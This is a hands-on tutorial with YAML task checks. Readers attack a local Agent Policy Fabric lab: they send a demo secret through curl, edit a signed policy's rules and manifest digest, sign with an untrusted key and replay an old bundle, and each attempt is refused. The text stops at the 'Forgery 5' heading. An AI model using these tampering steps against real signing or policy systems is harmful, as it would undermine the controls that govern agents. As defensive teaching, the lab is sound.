---
kind: tutorial

title: "Loki Versus the Seal: Who Holds the Policy Signing Key"

description: |
  An agent's sandbox is only as safe as the policy it runs under, so who can
  change that policy? Try a forger's attempts: write the policy files and call
  the reload endpoint, but has no signing key, and watch Agent Policy
  Fabric refuse each forgery for its own reason.

categories:
  - security

tagz:
  - openshell
  - cedar
  - supply-chain
  - signing

createdAt: 2026-12-10
updatedAt: 2026-12-10

playground:
  # The lab needs Docker, an Agent Policy Fabric clone and an OpenShell development build on the same machine.
  name: docker
  machines:
  - name: docker-01

tasks:
  verify_lab_running:
    run: |
      docker inspect apf-policy-service-1 >/dev/null 2>&1 || exit 1
      [ -x /home/laborant/kit/publish ]
    hintcheck: |
      if ! docker inspect apf-policy-service-1 >/dev/null 2>&1; then
        echo "The policy service is not running. In the repository, run: cargo xtask lab3 --setup"
      else
        k="$(cd /home/laborant/../../../../../.. 2>/dev/null && pwd)/.scratch/lab3/kit"
        echo "Copy the forger's kit into this folder. In your second terminal, in the working folder:"
        echo "  cp -R '$k' kit"
      fi

  verify_act0_signer:
    needs:
      - verify_lab_running
    run: |
      [ "x(.input)" = "lab3-signer" ]
    hintcheck: |
      echo "Read the apf.nvidia.com/signer-identity annotation of the sandbox lab3."

  verify_secret_redacted:
    needs:
      - verify_act0_signer
    run: |
      docker cp apf-policy-gateway-1:/var/log/apf/audit/apf-policy-gateway-middleware-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .decision == "allow" and .reason_code == "middleware.allowed_with_findings")' >/dev/null
    hintcheck: |
      echo "Send the message that carries the secret: the curl command with APF-DEMO-STRING-42 in its body."

  verify_tool_denied:
    needs:
      - verify_secret_redacted
    run: |
      [ "x(.input)" = "deny-secret" ]
    hintcheck: |
      echo "Run decisions and read the why field of the denied tool call. Enter the part after the slash."

  verify_direct_edit_refused:
    needs:
      - verify_tool_denied
    run: |
      docker cp apf-policy-gateway-1:/var/log/apf/audit/apf-policy-gateway-interceptor-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .event_type == "config_governance" and .outcome == "refused")' >/dev/null
    hintcheck: |
      echo "Try to add an endpoint to the sandbox's policy yourself: os3 policy update lab3 --add-endpoint example.com:443:read-only:rest:enforce"

  verify_control_published:
    needs:
      - verify_direct_edit_refused
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .event_type == "policy_activation" and .outcome == "success" and .policy_revision == 2)' >/dev/null
    hintcheck: |
      echo "Publish the genuine revision 2: kit/publish kit/v2"

  verify_f1_hash:
    needs:
      - verify_control_published
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .outcome == "refused" and .rejection_reasons == ["manifest_hash_mismatch"])' >/dev/null
    hintcheck: |
      echo "Copy kit/v2 to f1, change the forbid after @id(\"deny-secret\") into a permit, and publish f1."

  verify_f2_signature:
    needs:
      - verify_f1_hash
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .outcome == "refused" and (.error.message | contains("cryptographic verification failed")))' >/dev/null
    hintcheck: |
      echo "Copy f1 to f2, replace the rule file's old digest in manifest.yaml with its new one, and publish f2."

  verify_f3_trust_root:
    needs:
      - verify_f2_signature
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .outcome == "refused" and (.error.message | contains("trust_root_unknown: forger")))' >/dev/null
    hintcheck: |
      echo "Copy f1 to f3, sign it with your own key (kit/sign f3 kit/forger.seed forger 99), and publish f3."

  verify_f4_replay:
    needs:
      - verify_f3_trust_root
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .outcome == "refused" and .rejection_reasons == ["counter_regression"])' >/dev/null
    hintcheck: |
      echo "Publish the genuine revision 1: kit/publish kit/v1"

  verify_f5_expired:
    needs:
      - verify_f4_replay
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .outcome == "refused" and .rejection_reasons == ["bundle_expired"])' >/dev/null
    hintcheck: |
      echo "Publish the old genuine bundle at revision 3: kit/publish kit/old-r3"

  verify_f5b_both:
    needs:
      - verify_f5_expired
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s 'any(.[]; .outcome == "refused" and (.rejection_reasons | index("bundle_expired") and index("counter_regression")))' >/dev/null
    hintcheck: |
      echo "Publish the old genuine bundle at revision 1: kit/publish kit/old-r1"

  verify_still_revision_2:
    needs:
      - verify_f5b_both
    run: |
      docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -e -s '[.[] | select(.event_type == "policy_activation" and .outcome == "success") | .policy_revision] | (. - [1, 2]) == []' >/dev/null
    hintcheck: |
      echo "Something other than revisions 1 and 2 was activated. Start again with cargo xtask lab3 --setup."

  verify_restart_fails_closed:
    needs:
      - verify_still_revision_2
    run: |
      [ "$(docker inspect -f '{{.RestartCount}}' apf-policy-service-1)" -ge 2 ] || exit 1
      n=$(docker cp apf-policy-service-1:/var/log/apf/audit/apf-policy-service-audit.jsonl - 2>/dev/null | tar -xO \
        | jq -s '[.[] | select(.outcome == "refused" and .rejection_reasons == ["counter_regression"])] | length')
      [ "$n" -ge 3 ]
    timeout_seconds: 60
    hintcheck: |
      echo "Restart the policy service with docker restart apf-policy-service-1, and give Docker a minute."
---

Loki could not break the oaths.
So he means to rewrite them.

In Asgard an oath is written down, and Odin sets his seal on it.
The hall keeps the newest sealed oath and lives by it.
Loki has a quick hand, a good knife for carving, and a key to the room where the oaths are kept.
He does not have Odin's seal.

::remark-box
---
kind: info
---
The Prose Edda has no story of Loki forging a seal.
This one is ours, told in the Edda's world, and each part of it is a real check in the policy service.
::

The chapters before this one stop an agent from acting.
This one asks who may write the rules the agent acts under.
In Chapter 1 you loaded a policy with one command, `openshell policy set`.
Anyone who could run that command could have loaded a policy with no forbids in it, and the wall would have enforced that just as faithfully.

[Agent Policy Fabric](https://github.com/NVIDIA/agent-policy-fabric) (APF) sits in front of OpenShell and decides which policy a sandbox gets.
It packs policy into a **signed bundle**, and its policy service loads a bundle only after a series of checks.
Every OpenShell sandbox is then admitted under the bundle the service holds.

Four words carry the whole chapter:

- A **digest** is a short fingerprint computed from a file. Change one character of the file and the digest changes.
- A **manifest** is the bundle's table of contents: each rule file's name and digest, a revision number, and an expiry time.
- A **signature** is a value computed from the manifest with a private **signing key**. Anyone with the matching public key can check it, and nobody without the private key can make one.
- A **trust root** is the list of public keys the service accepts. It is fixed before any bundle arrives.

Words you don't know are in the [glossary](../../docs/glossary.md).

This chapter has two halves, and in both you test your own defences by doing what Loki would do.
First you send what he would send and watch the oaths at work: APF reads each request, takes a secret out of one message, and refuses another outright.
Then you run his forgeries against your own seal.

**Your role.** In the terminal you run Loki's requests and Loki's forgeries yourself, the way a keeper tries an attack before the attacker does. In the browser you are one of Asgard's keepers, never Loki. Loki is always the agent, and he runs in the terminal.
The browser has nothing to press in this chapter. Its page shows the logs.

For the forgeries you have what Loki would have. You can write files where the policy service reads bundles, and you hold the token for its reload endpoint.
You do not have the signing key.
In other words, you attack the administration point.
Each attempt to change the policy without it fails a different check, and the service's audit log says which one.

After completing it, you understand:

- How to tell which signed policy a sandbox runs under, and who signed it.
- Which layer allows, rewrites or denies a request, and where each decision is recorded.
- Why editing a sandbox's policy directly stops working once APF governs it.
- Which check catches each way of tampering with a bundle, and what none of them catch.

## Coverage

This chapter shows APF admitting a sandbox under a signed bundle, judging the content of requests, and refusing six tampered or stale bundles.
It does not show how a real deployment keeps its signing key offline, or what happens when that key is stolen.
The [reference](../../docs/reference.md#what-chapter-3-does-not-show) lists every limit.

Loki is not a model here.
His hand is `curl` inside the sandbox, sending to `httpbin.org`, a public service that echoes back exactly what it received.
That echo is how you see what really left the hall.

## Prerequisites

- [Devbox](https://www.jetify.com/devbox) and Docker, with Docker running.
- This repository, cloned. Commands that start with `devbox` or `cargo xtask` are run in its folder.
- [Chapter 1](../1-cedar-policy-for-an-agent-sandbox/index.md), for sandboxes, `permit` and `forbid`, and [Chapter 0](../0-an-agent-with-no-wall/index.md), for what an MCP tool call is.
- An internet connection, for `httpbin.org`, and ports 8080, 8081 and 8099 free.
- A web browser on the same machine, for the page that shows the logs.
- [mise](https://mise.jdx.dev), a tool installer that Agent Policy Fabric's build uses. Install it as its site describes.
- A one-time setup that Devbox can't do for you: a copy of Agent Policy Fabric, and some container images.

## One-time setup

- **What it is:** three steps that fetch Agent Policy Fabric and the container images this chapter runs on.
- **Why it's here:** unlike the other chapters, this one runs software Devbox can't install for you.
- **What you'll do:** clone and build one tool, pull and tag three images, and build two more.
- **Why you're doing it:** the lab drives APF's own test harness, and the harness expects these names.
- **How to check it worked:** the last command in this section prints six lines.

You do this once.
Open a terminal in this repository's folder and run:

```sh
devbox shell
```

Run the three steps in that shell, one at a time.
Paste each block whole.
Check first that mise is visible inside that shell. This should print a version:

```sh
mise --version
```

Step 1 gets Agent Policy Fabric, at the commit this lab was written against, and builds its bundle tool.
`mise trust` tells mise that this clone's tool list may be used:

```sh
git clone https://github.com/NVIDIA/agent-policy-fabric ../agent-policy-fabric
(cd ../agent-policy-fabric && git checkout 5bc7544 && mise trust && mise install \
  && cargo build --release -p apf-compile)
```

The build uses the `cargo` that Devbox provides, and takes a few minutes the first time.
It is done when the last line starts with `Finished`.
If the build fails with "Config files ... are not trusted", `mise trust` did not run in the clone.

Step 2 gets three OpenShell images and gives them the names APF's test harness asks for.
They are pinned to the builds this chapter was tested with.
OpenShell's `dev` tag moves every few hours, and a later gateway build no longer carries the part this harness needs:

```sh
G=d0e09e4ffb20a8b2e4a35df4c26db54743fc72ea
S=c930a6d308c14f240715bd65268c94f5733412af
docker pull quay.io/ai-openshell/gateway:$G
docker pull quay.io/ai-openshell/supervisor:$S
docker pull quay.io/ai-openshell/sandbox:$S
docker tag quay.io/ai-openshell/gateway:$G    quay.io/ai-openshell/gateway:dev-quay
docker tag quay.io/ai-openshell/gateway:$G    ghcr.io/nvidia/openshell/gateway:dev-quay
docker tag quay.io/ai-openshell/supervisor:$S quay.io/ai-openshell/supervisor:dev-quay
docker tag quay.io/ai-openshell/sandbox:$S    quay.io/ai-openshell/sandbox:dev-quay
```

`G` names the gateway build and `S` the supervisor and sandbox build. The other lines use them, so paste the block whole.
It is done when the last `docker tag` returns. The tag lines print nothing.

If `devbox run lab3` later stops with "compute driver binary openshell-driver-docker not found", the `dev-quay` gateway tag points at a newer build: run this step again.

Step 3 builds APF's two images. The harness builds them, starts a stack, runs `true`, and takes the stack down again:

```sh
(cd ../agent-policy-fabric && mise exec -- e2e/with-compose-stack.sh --build -- true)
```

It takes several minutes the first time, most of it building.
It is done when the last line reads `ok   project apf down`.

You are ready when this prints six lines:

```sh
docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'apf-policy-(service|gateway):dev|dev-quay'
```

If `devbox run lab3` stops early, its last line names what is missing.

## Start the lab

- **What it is:** a running APF policy service, an OpenShell gateway behind it, and a kit of files for you.
- **Why it's here:** a forger needs something real to try to fool.
- **What you'll do:** start the stack and copy the kit into your working folder.
- **Why you're doing it:** the kit gives you everything Loki has in the story: the bundle files, the reload token, and a key of your own. It does not have the authority's private key.
- **How to check it worked:** the first task turns green.

In a terminal in the repository folder, run the line below.
The `devbox shell` you used for the setup will do, or a fresh terminal.

```sh
devbox run lab3
```

It also starts the gateway the other chapters use, on its usual port. This chapter's own gateway, with APF in front, is a second one.

It takes about two minutes.
Leave that terminal running: it shows the task checks, and it is where you type an answer when a task asks for one.
If you'd rather run the steps one at a time, they are:

```sh
cargo xtask up
cargo xtask lab3 --setup
cargo xtask tutorial 3-signed-policy-bundles
```

The setup step does this:

It makes two keys: the authority's key, `lab3-signer`, and the forger's key, `forger`.
It starts APF and an OpenShell gateway with APF's own test harness, and publishes revision 1 signed by the authority's key.
Then it prepares a kit for you and prints where it is.

Open a second terminal. In the repository folder, run:

```sh
devbox shell
```

Go to the working folder: paste the `cd` line the first terminal printed.
(On iximiuz Labs, a hosted playground these tutorials can also run on, it is your home directory.)
Stay in that folder. Every command in this chapter is run from it, except where the text says "in the repository".

The first terminal also prints a link, `http://127.0.0.1:8099`.
Open it in a browser: once you have made a sandbox, that page shows its log and APF's audit log, updating by themselves.
The log pane's first line names the sandbox it is showing. It should say `lab3`. If it names another, that sandbox is left over from an earlier chapter and has logged more recently: it will change once `lab3` makes a request.

Copy the kit into the working folder, then look at what you have.
The first terminal printed the copy line with the full path for your machine: it starts with `cp -R` and ends with `/lab3/kit' kit`. Paste it into the second terminal, in the working folder.
If you can't find it, this is the same copy with a path relative to the working folder. It works only from that folder:

```sh
cp -R ../../../../../lab3/kit kit
```

Then list the kit:

```sh
ls kit
```

```
forger.pub  forger.seed  lab3-signer.pub  old-r1  old-r3  publish  sign  template.yaml  v1  v2
```

The kit has the two genuine revisions (`v1`, `v2`), two old genuine bundles whose validity has run out (`old-r1`, `old-r3`), the forger's key pair, the authority's **public** key, and two scripts.
`forger.seed` is the private half of the forger's key pair, the half that signs. `forger.pub` is the public half.
`publish DIR` copies a bundle to where the service reads bundles and then asks the service to load it. That request goes to the service's reload endpoint, an address that accepts "load this bundle now", and it carries a token, a password the service checks before it will even look.
`sign DIR SEED KEYID REVISION` signs a bundle with the private key in `SEED`. It uses `template.yaml`, which you won't need to open.
Don't edit anything under `kit`. You will work on copies.
If you ever need a fresh kit, remove the old one and copy it again:

```sh
rm -rf kit
cp -R ../../../../../lab3/kit kit
```

::simple-task
---
:tasks: tasks
:name: verify_lab_running
---
#active
Waiting for the policy service and for the kit in `kit`...
#completed
APF is running, and your kit is ready.
::

## Who wrote the rules

- **What it is:** the annotations APF puts on every sandbox it admits. An annotation is a named label, and these name the bundle behind the sandbox.
- **Why it's here:** before attacking the seal, find out whose seal is in force.
- **What you'll do:** create a sandbox and read three of its annotations.
- **Why you're doing it:** this is the evidence a real operator would use to answer "which policy is this agent running under, and who signed it?"
- **How to check it worked:** you can name the bundle's signer from the sandbox's annotations.

*Before he forges anything, Loki looks at whose seal the hall obeys.*

APF has two services, and it names each part by its role in the standard policy vocabulary:

| Role | Who holds it | What it does here |
| --- | --- | --- |
| Policy administration point | APF's **policy service** | Holds the signed bundle, checks it, and hands policy out. It never judges a request |
| Policy decision point | APF's **policy gateway**, and Cedar in each sandbox's supervisor | The policy gateway is the part OpenShell talks to. It passes each new sandbox the policy the policy service holds, and judges what requests carry. Where a request may go, the supervisor still decides with Cedar, as in Chapter 1 |
| Policy information point | APF's information providers | Supply facts a decision needs. This lab doesn't use any |
| Policy enforcement point | The OpenShell runtime: its gateway and each sandbox's supervisor | Builds the sandbox and carries each decision out. In Chapters 1 and 6 the OpenShell gateway was also the administration point, because you set policy on it directly. Here it no longer accepts policy from its operator, so it only enforces |

[APF's architecture page](https://docs.nvidia.com/agent-policy-fabric/about/architecture) gives the reason for the split: each role is held by a different party, so nothing can both write policy and enforce it.
In Chapter 1 you directed the administration point with one command. Here it is a service that accepts policy only under a seal.
When OpenShell creates a sandbox, the policy gateway supplies the policy and stamps the sandbox with annotations that say where that policy came from.

This chapter runs its own OpenShell gateway on `127.0.0.1:8080`, with APF in front of it.
Create a sandbox there and read its APF annotations.
You pass no `--policy` this time: APF supplies it.

```sh
os3() { openshell --gateway-endpoint http://127.0.0.1:8080 "$@"; }
os3 sandbox create --name lab3 --detach -- sleep 3600
until os3 sandbox exec --name lab3 --no-tty -- true 2>/dev/null; do sleep 2; done
os3 sandbox get lab3 -o json | jq '.annotations | {
  bundle: .["apf.nvidia.com/bundle-id"],
  version: .["apf.nvidia.com/policy-version"],
  signer: .["apf.nvidia.com/signer-identity"] }'
```

```json
{
  "bundle": "cedar-demo-bundle",
  "version": "1",
  "signer": "..."
}
```

`sandbox create` prints `Container created` within a few seconds, and the `until` line returns when the sandbox is ready.
The sandbox runs for an hour. If you take longer, delete it, and run the `sandbox create` and `until` lines again:

```sh
os3 sandbox delete lab3
```
`os3`, and the helpers `sb` and `decisions` you define below, exist only in this terminal. If you open a new one, define them again.

::user-input-task
---
:tasks: tasks
:name: verify_act0_signer
:validateRegex: ^[a-z0-9-]+$
---
#active
Enter the signer identity of the bundle behind the sandbox.
#completed
The sandbox runs revision 1 of `cedar-demo-bundle`, signed by `lab3-signer`.
::

## A message that may leave

- **What it is:** an ordinary request from inside the sandbox, passed by both layers of the wall.
- **Why it's here:** before you see a rule stop something, see what "allowed" looks like here.
- **What you'll do:** send a harmless message out with `curl`, and one request the policy doesn't list.
- **Why you're doing it:** to tell the two layers apart. OpenShell checks where a request goes. APF checks what it carries.
- **How to check it worked:** the first request is echoed back unchanged, and the second returns `policy_denied`.

*The oath says what may be carried out of the hall. Most things may.*

Define a helper that runs a command inside the sandbox, and send a message:

```sh
sb() { os3 sandbox exec --name lab3 --no-tty -- "$@"; }
sb curl -s https://httpbin.org/anything -H 'content-type: application/json' \
  -d '{"text":"Sweep Valhalla"}' | jq -c '{data}'
```

```json
{"data":"{\"text\":\"Sweep Valhalla\"}"}
```

`httpbin.org` echoes what it received in `data`.
The message arrived as it was sent.
If you get nothing back, or an HTML error page, `httpbin.org` itself is busy: wait a moment and run the command again.
A refusal by the wall always comes back as JSON with an `error` field.

Now a request the policy doesn't list:

```sh
sb curl -s https://httpbin.org/ip
```

```json
{"error":"policy_denied","policy":"httpbin","rule":"GET /ip","detail":"GET /ip not permitted by policy", ...}
```

This is the same wall as Chapter 1.
The sandbox's policy lists the hosts, methods and paths it may reach, and OpenShell refuses the rest.
APF was never asked.
So two decision points are at work in this chapter. For where a request may go, the supervisor still decides by itself, as in Chapter 1, with the policy the bundle supplied. For what a request carries, it asks APF's policy gateway.
The difference is where the policy came from: you didn't load it, the bundle did.

## Frigg's secret in a message

- **What it is:** a content rule, one that reads the body of a request and not only its address.
- **Why it's here:** every rule in Chapter 1 was about where a request went. A secret can leave through a door that is allowed.
- **What you'll do:** send the same kind of message, with a secret in it.
- **Why you're doing it:** to see APF change a request on its way out, and to find the record of it.
- **How to check it worked:** the echo shows the body was replaced, and the audit log records a finding.

*Frigg keeps a secret, and the oath says no message may carry it out. Loki writes it into an ordinary note and sends the note.*

The demo bundle treats any text shaped like `APF-DEMO-STRING-` and a number as a secret.
Send one:

```sh
sb curl -s https://httpbin.org/anything -H 'content-type: application/json' \
  -d '{"text":"deploy key APF-DEMO-STRING-42"}' \
  | jq -c '{data, event: .headers["X-Openshell-Middleware-Apf-Event"]}'
```

```json
{"data":"{\"apf_redacted\": true, \"reason\": \"credential pattern detected\"}","event":"demo_secret"}
```

The request was allowed, and it is not the request Loki sent.
APF's decision came back with a rewrite, and the supervisor applied it: the whole body was replaced before it left, so the secret never reached the other side.

What Loki sees is the echo.
The evidence is APF's own audit log.
Define a short command for reading it:

```sh
decisions() { docker exec apf-policy-gateway-1 cat /var/log/apf/audit/apf-policy-gateway-middleware-audit.jsonl \
  | jq -c 'select(.event_type == "authorization")
      | {verb, decision, reason_code, findings: [.findings[]? | .kind + "/" + .label], why: .error.message}'; }
decisions
```

```json
{"verb":"http.post","decision":"allow","reason_code":"middleware.allowed","findings":[],"why":null}
{"verb":"http.post","decision":"allow","reason_code":"middleware.allowed_with_findings","findings":["secret_detected/demo_secret"],"why":null}
```

One line for each request APF judged. You will have more lines if you repeated a request.
The second was allowed with a finding: a secret was detected, and the record says so without repeating the secret.
The `GET /ip` request is not here, because OpenShell stopped it before APF was asked.

::simple-task
---
:tasks: tasks
:name: verify_secret_redacted
---
#active
Waiting for APF to record a request allowed with a finding...
#completed
The secret was taken out of the message before it left, and APF's audit log has the finding.
::

## The secret, handed to a tool

- **What it is:** a tool call that carries the secret, in the MCP format from Chapter 0.
- **Why it's here:** rewriting a note is safe. Rewriting the arguments of a tool call could change what the tool does, so the rule for tools is stricter.
- **What you'll do:** send a tool call with the secret in its arguments.
- **Why you're doing it:** to see a request refused for what it carries, and to find the name of the rule that refused it.
- **How to check it worked:** the request returns `middleware_denied`, and the audit log names the rule.

*So Loki stops writing notes. He gives the secret to a tool and asks the tool to carry it.*

```sh
sb curl -s https://httpbin.org/anything -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"github_repo_read","arguments":{"note":"APF-DEMO-STRING-7"}}}'
```

```json
{"error":"middleware_denied","detail":"Request rejected by configured middleware","policy":"httpbin","middleware":"apf_content_policy","reason_code":"policy_denied", ...}
```

Refused, and it never reached `httpbin.org`.
There is no real tool at the other end.
APF treats any request whose body has the shape of an MCP `tools/call` as a tool call, wherever it is going.
In the output, "middleware" is OpenShell's word for a checker it hands requests to, and `apf_content_policy` is APF.
As in Chapter 1, the agent is told little about why.
Read the audit log again:

```sh
decisions | tail -1
```

```json
{"verb":"tool.github_repo_read","decision":"deny","reason_code":"middleware.policy_denied","findings":["secret_detected/demo_secret"],"why":"..."}
```

The `why` field names the rule file and the rule inside it.

::user-input-task
---
:tasks: tasks
:name: verify_tool_denied
:validateRegex: ^[a-z-]+$
---
#active
Which rule denied the tool call? Enter the rule's name: the part of `why` after the slash.
#completed
`deny-secret`, in the rule file `security-content-gate`. Remember that name. It is the rule you will try to rewrite.
::

That rule is a Cedar `forbid`, like the ones you wrote in Chapter 1.
It lives in the bundle, in `kit/v1/rules/security-content-gate.yaml`:

```text
    @id("deny-secret")
    forbid (principal, action, resource)
    when { context.has_tool_name && context.annotations.secret_detected };
```

## Loki edits the policy himself

- **What it is:** a direct change to the sandbox's policy from the command line, as in Chapter 1.
- **Why it's here:** in Chapter 1, whoever could run one command could replace the rules. This is what APF takes away.
- **What you'll do:** try to add an allowed endpoint to the sandbox's policy from the command line.
- **Why you're doing it:** to see that the only way left to change the policy is a new signed bundle.
- **How to check it worked:** the command fails with "policy is managed by APF".

*The oath is in his way. In the first hall he tried, a word to the steward was enough to change it.*

In Chapter 1 you replaced a whole policy with `openshell policy set`.
`policy update` is a smaller change: it adds one thing to the policy a sandbox already has.
Here it asks to allow one more endpoint, written as host, port, access, protocol and enforcement mode:

```sh
os3 policy update lab3 --add-endpoint example.com:443:read-only:rest:enforce
```

```
... message: "direct policy mutation not permitted; policy is managed by APF"
```

::simple-task
---
:tasks: tasks
:name: verify_direct_edit_refused
---
#active
Waiting for APF to refuse a direct change to the sandbox's policy...
#completed
Refused. With APF in front, a policy changes only when a new signed bundle is published.
::

The command you ran speaks to the OpenShell gateway. With APF in front, the gateway asks APF before it changes a sandbox's policy, and APF refused: the runtime no longer takes policy from its own operator.
Policy now comes from the administration point only.

So the oaths are kept by the bundle, and the bundle is kept by its seal.
The rest of this chapter is about the seal.

## The authority publishes

- **What it is:** a control, the honest case run first.
- **Why it's here:** every later step ends in a refusal. You need to know a refusal means "forgery caught" and not "nothing ever works".
- **What you'll do:** publish revision 2, which the authority really signed.
- **Why you're doing it:** if a genuine bundle is accepted, then a rejected one was rejected for what is in it.
- **How to check it worked:** the service answers `HTTP 200`, and the task turns green when its audit log records revision 2 as active.

*Odin seals a new oath and sends it to the hall. The hall reads the seal, knows it, and lives by the new oath from then on.*

From here on you work with the bundle files in `kit`.
First, a change made the right way, by the one who holds the seal.
The authority signed revision 2 with its key.
`kit/v2` holds the same rules as `kit/v1`, including `deny-secret`, under a higher revision number.
The sandbox you made keeps the policy it was admitted under.
Publish `kit/v2`:

```sh
kit/publish kit/v2
```

```
{"status":"refreshed","policy_digest":"a7002b3d...","version":2}
HTTP 200
```

The service answers `HTTP 200` and reports version 2.
That shows the reload path works: a refusal later is the checks at work, not a broken endpoint.

::simple-task
---
:tasks: tasks
:name: verify_control_published
---
#active
Waiting for revision 2 to be activated...
#completed
Revision 2 is active. The service accepted a bundle signed by the key it trusts.
::

## Forgery 1: edit a rule

- **What it is:** the simplest forgery, changing a rule in place.
- **Why it's here:** it is what anyone with write access to the files would try first.
- **What you'll do:** turn one `forbid` into a `permit` in a copy of the bundle, and publish the copy.
- **Why you're doing it:** to see the first check, which compares each file with the digest the manifest lists for it.
- **How to check it worked:** the service answers `HTTP 500`, and its audit log gives the reason `manifest_hash_mismatch`.

*At night Loki unrolls the newest oath and changes one word. Where it said that nothing may carry a secret out, now it says anything may. Every oath carries a tally of its own words, and Odin sealed the tally.*

The rule that refused Loki's tool call, `deny-secret`, is in the bundle's file `rules/security-content-gate.yaml`.
These are the two lines to find in it:

```text
    @id("deny-secret")
    forbid (principal, action, resource)
```

Make your own copy of the bundle:

```sh
cp -R kit/v2 f1
```

Open `f1/rules/security-content-gate.yaml` in an editor, the copy and not the file under `kit`, and change that `forbid` to `permit`.
Check your edit, then publish the copy:

```sh
grep -A1 '@id("deny-secret")' f1/rules/security-content-gate.yaml
kit/publish f1
```

The `grep` should show `permit (principal, action, resource)` on its second line.
If it still says `forbid`, the later forgeries won't mean anything, so fix it first.

```
refresh failed: bundle verification failed: ["manifest_hash_mismatch: rules/security-content-gate.yaml: declared 8e852fe5..., actual 6f0dc9b5..."]
HTTP 500
```

The service refuses it with `HTTP 500`, and `publish` prints the reason it was given.
That line is the service's answer to the forger, whose part you are trying out.
The evidence is the service's own audit log:

```sh
docker exec apf-policy-service-1 cat /var/log/apf/audit/apf-policy-service-audit.jsonl \
  | jq -c 'select(.outcome == "refused") | {reasons: .rejection_reasons, message: .error.message}'
```

```json
{"reasons":["manifest_hash_mismatch"],"message":"manifest_hash_mismatch: rules/security-content-gate.yaml: declared 8e852fe5..., actual 6f0dc9b5..."}
```

The audit log is written by the policy service, not by you.
Run this command again after each forgery below: it prints one line for every refusal so far.

::simple-task
---
:tasks: tasks
:name: verify_f1_hash
---
#active
Waiting for the policy service to refuse your edited rule file...
#completed
`manifest_hash_mismatch`: the manifest lists the rule file's digest, and your file no longer matches it.
::

## Forgery 2: fix the digest

- **What it is:** a forgery that also edits the manifest, so the digests match again.
- **Why it's here:** the last refusal named the mismatch, so the obvious next move is to remove it.
- **What you'll do:** replace the old digest in the manifest with the digest of your edited file, and publish.
- **Why you're doing it:** to see why the manifest is signed: a list of fingerprints protects nothing if the list can be rewritten.
- **How to check it worked:** the audit log gives `signature_invalid`, with the message `cryptographic verification failed`.

*The hall counted the words and the tally was wrong. So Loki scratches out the tally and writes a new one that matches. But the seal was pressed over the tally.*

The manifest is a text file in your copy.
Update the digest in it to match your edited rule file:

```sh
cp -R f1 f2
old=$(shasum -a 256 kit/v2/rules/security-content-gate.yaml | cut -d' ' -f1)
new=$(shasum -a 256 f2/rules/security-content-gate.yaml | cut -d' ' -f1)
sed -i.bak "s/$old/$new/" f2/manifest.yaml && rm f2/manifest.yaml.bak
grep -c "$new" f2/manifest.yaml
kit/publish f2
```

The `grep` should print `1`: the manifest now lists the new digest.
If it prints `0`, the old digest was not found, which means `kit/v2` or `f1` is not what the earlier steps left. Remove your copies and take a fresh kit with the lines below, then redo Forgery 1.

```sh
rm -rf kit f1 f2 f3
cp -R ../../../../../lab3/kit kit
```

```
refresh failed: bundle verification failed: ["signature_invalid: cryptographic verification failed"]
HTTP 500
```

::simple-task
---
:tasks: tasks
:name: verify_f2_signature
---
#active
Waiting for the policy service to refuse your corrected manifest...
#completed
`signature_invalid`: the signature covers the manifest, so changing a digest in it breaks the signature.
::

## Forgery 3: sign it yourself

- **What it is:** a bundle with a perfectly valid signature, made with the wrong key.
- **Why it's here:** the last refusal was about the signature, and you have a key that can make one.
- **What you'll do:** sign your edited bundle with the forger's key and publish it.
- **Why you're doing it:** to see the difference between "is this signed?" and "is this signed by someone I already trust?"
- **How to check it worked:** the audit log gives `signature_invalid`, and its message says `trust_root_unknown: forger`.

*If the seal is the problem, Loki will bring a seal. He carves his own, a fine one, and presses it into fresh wax.*

You have a key.
Sign your edited bundle with it, and claim a high revision while you are at it:

```sh
cp -R f1 f3
kit/sign f3 kit/forger.seed forger 99
kit/publish f3
```

`sign` prints the digest of every file in the bundle and then `signed bundle written to f3/manifest.yaml`.
The signing worked. The question is whether anyone will accept it:

```
refresh failed: bundle verification failed: ["signature_invalid: trust_root_unknown: forger (loaded: [\"lab3-signer\"])"]
HTTP 500
```

::simple-task
---
:tasks: tasks
:name: verify_f3_trust_root
---
#active
Waiting for the policy service to refuse the bundle you signed...
#completed
The signature is valid, but `forger` is not a trusted key. APF reports this as `signature_invalid`, with `trust_root_unknown` in the detail.
::

## Forgery 4: replay an old bundle

- **What it is:** a replay: a genuine, correctly signed bundle, presented again after a newer one.
- **Why it's here:** you can't make a signature, so use one the authority already made. An older policy may be a weaker one.
- **What you'll do:** publish the genuine revision 1 while revision 2 is active.
- **Why you're doing it:** to see that a valid signature says who wrote a bundle, not whether it is the latest.
- **How to check it worked:** the audit log gives `counter_regression`.

*Loki stops forging and starts finding. In a chest he finds an older oath, every word of it Odin's, the seal unbroken.*

Revision 1 is genuine: the authority signed it.
Publish it again:

```sh
kit/publish kit/v1
```

```
refresh failed: bundle verification failed: ["counter_regression: bundle counter 1 <= high-water-mark 2"]
HTTP 500
```

::simple-task
---
:tasks: tasks
:name: verify_f4_replay
---
#active
Waiting for the policy service to refuse the replayed revision 1...
#completed
`counter_regression`: the service remembers the highest revision it accepted, 2, which its message calls the high-water mark, and refuses anything lower.
::

## Forgery 5: an expired bundle

